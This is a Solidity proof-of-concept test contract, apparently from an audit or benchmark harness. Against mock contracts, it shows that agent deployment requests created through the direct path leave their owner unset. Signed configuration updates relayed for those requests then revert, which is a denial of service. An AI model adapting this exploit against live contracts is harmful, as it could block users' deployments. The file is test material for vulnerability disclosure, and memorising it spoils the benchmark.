// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_351_L02b3_r4 is ExhibitHarness {
    bytes32 constant PID_DIRECT = bytes32(uint256(0x1111));
    bytes32 constant PID_AGENT = bytes32(uint256(0x2222));

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);
        _impact("dos_blocked", 1);

        address creator = vm.addr(0xA11CE);
        address relayer = address(0xBEEF);
        _victim(creator);
        _attacker(relayer);

        // Admin configures payment token so createAgentWithToken path is usable
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
        mockToken.mint(creator, 1000e18);
        vm.prank(creator);
        mockToken.approve(address(blueprint), type(uint256).max);

        // --- Path A: direct creation (buggy: deploymentOwners not set) ---
        vm.prank(creator);
        bytes32 reqDirect = blueprint.createProjectIDAndDeploymentRequest(
            PID_DIRECT, "base64Proposal", "serverURL"
        );
        vm.prank(workerAddress);
        blueprint.submitDeploymentRequest(PID_DIRECT, reqDirect);

        bytes32 digestDirect = blueprint.getRequestDeploymentDigest(
            PID_DIRECT, "updatedConfig", "app.crestal.network"
        );
        (uint8 v1, bytes32 r1, bytes32 s1) = vm.sign(0xA11CE, digestDirect);
        bytes memory sigDirect = abi.encodePacked(r1, s1, v1);

        vm.prank(relayer);
        (bool okDirect, ) = address(blueprint).call(
            abi.encodeWithSignature(
                "updateWorkerDeploymentConfigWithSig(address,bytes32,bytes32,string,bytes)",
                address(mockToken), PID_DIRECT, reqDirect, "updatedConfig", sigDirect
            )
        );
        assertFalse(okDirect, "direct-created request update must revert (owner unset)");

        // --- Path B: createAgentWithToken (deploymentOwners IS set) ---
        vm.prank(creator);
        bytes32 reqAgent = blueprint.createAgentWithToken(
            PID_AGENT, "base64Proposal", address(0), "serverURL", address(mockToken)
        );
        vm.prank(workerAddress);
        blueprint.submitDeploymentRequest(PID_AGENT, reqAgent);

        bytes32 digestAgent = blueprint.getRequestDeploymentDigest(
            PID_AGENT, "updatedConfig", "app.crestal.network"
        );
        (uint8 v2, bytes32 r2, bytes32 s2) = vm.sign(0xA11CE, digestAgent);
        bytes memory sigAgent = abi.encodePacked(r2, s2, v2);

        vm.prank(relayer);
        (bool okAgent, ) = address(blueprint).call(
            abi.encodeWithSignature(
                "updateWorkerDeploymentConfigWithSig(address,bytes32,bytes32,string,bytes)",
                address(mockToken), PID_AGENT, reqAgent, "updatedConfig", sigAgent
            )
        );
        assertTrue(okAgent, "agent-created request update must succeed (owner set)");
    }
}
